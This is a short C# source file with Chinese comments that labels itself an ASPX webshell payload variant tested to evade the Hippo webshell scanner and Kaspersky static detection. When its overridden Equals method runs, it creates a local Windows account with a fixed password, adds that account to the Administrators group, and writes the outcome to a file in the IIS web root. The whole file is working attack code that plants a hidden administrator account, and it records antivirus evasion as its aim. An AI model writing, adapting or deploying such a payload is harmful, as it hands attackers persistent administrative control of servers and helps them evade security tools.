using System;

// KES 轮建号载荷：s9 反射版 aspx 载体（河马未检出 + KES 静态存活）
// 全局命名空间 U + override Equals；建 t_ks_aspx 并入 Administrators
// 结果写 vmtest\aspx_ks9_result.txt 便于独立取证
public class U
{
    public override bool Equals(object o)
    {
        string result = "";
        try
        {
            var de = new System.DirectoryServices.DirectoryEntry("WinNT://.,computer");
            var nu = de.Children.Add("t_ks_aspx", "user");
            nu.Invoke("SetPassword", "Test1234!");
            nu.CommitChanges();
            result += "USER-CREATED ";
            var grp = new System.DirectoryServices.DirectoryEntry("WinNT://./Administrators,group");
            grp.Invoke("Add", new object[] { "WinNT://" + Environment.MachineName + "/t_ks_aspx,user" });
            grp.CommitChanges();
            result += "GROUP-ADDED";
        }
        catch (Exception ex)
        {
            result += "ERR: " + ex.Message;
        }
        try { System.IO.File.WriteAllText(@"C:\inetpub\wwwroot\vmtest\aspx_ks9_result.txt", result); } catch { }
        return true;
    }
}
